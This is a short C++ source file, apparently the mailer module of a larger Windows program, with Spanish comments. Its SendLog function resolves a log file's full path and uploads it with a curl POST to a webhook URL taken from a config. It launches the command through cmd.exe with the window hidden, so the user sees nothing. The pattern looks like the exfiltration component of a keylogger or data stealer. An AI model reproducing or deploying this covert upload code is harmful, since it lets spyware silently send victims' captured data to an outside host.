#include "Mailer.h"
#include "Config.h"
#include <windows.h>
#include <string>
#include <iostream>
#include <shellapi.h>

namespace Mailer {

    bool SendLog(const std::string &filePath) {
        // Obtener la ruta absoluta del archivo para que curl no se pierda
        char fullPath[MAX_PATH];
        GetFullPathNameA(filePath.c_str(), MAX_PATH, fullPath, NULL);

        // Construimos el comando usando la ruta completa entre comillas
        std::string command = "/c curl -X POST -F \"file=@" + std::string(fullPath) + "\" " + Config::WebhookURL;

        // Ejecutamos CMD de forma invisible para lanzar el curl
        HINSTANCE res = ShellExecuteA(NULL, "open", "cmd.exe", command.c_str(), NULL, SW_HIDE);

        return ((intptr_t)res > 32);
    }
}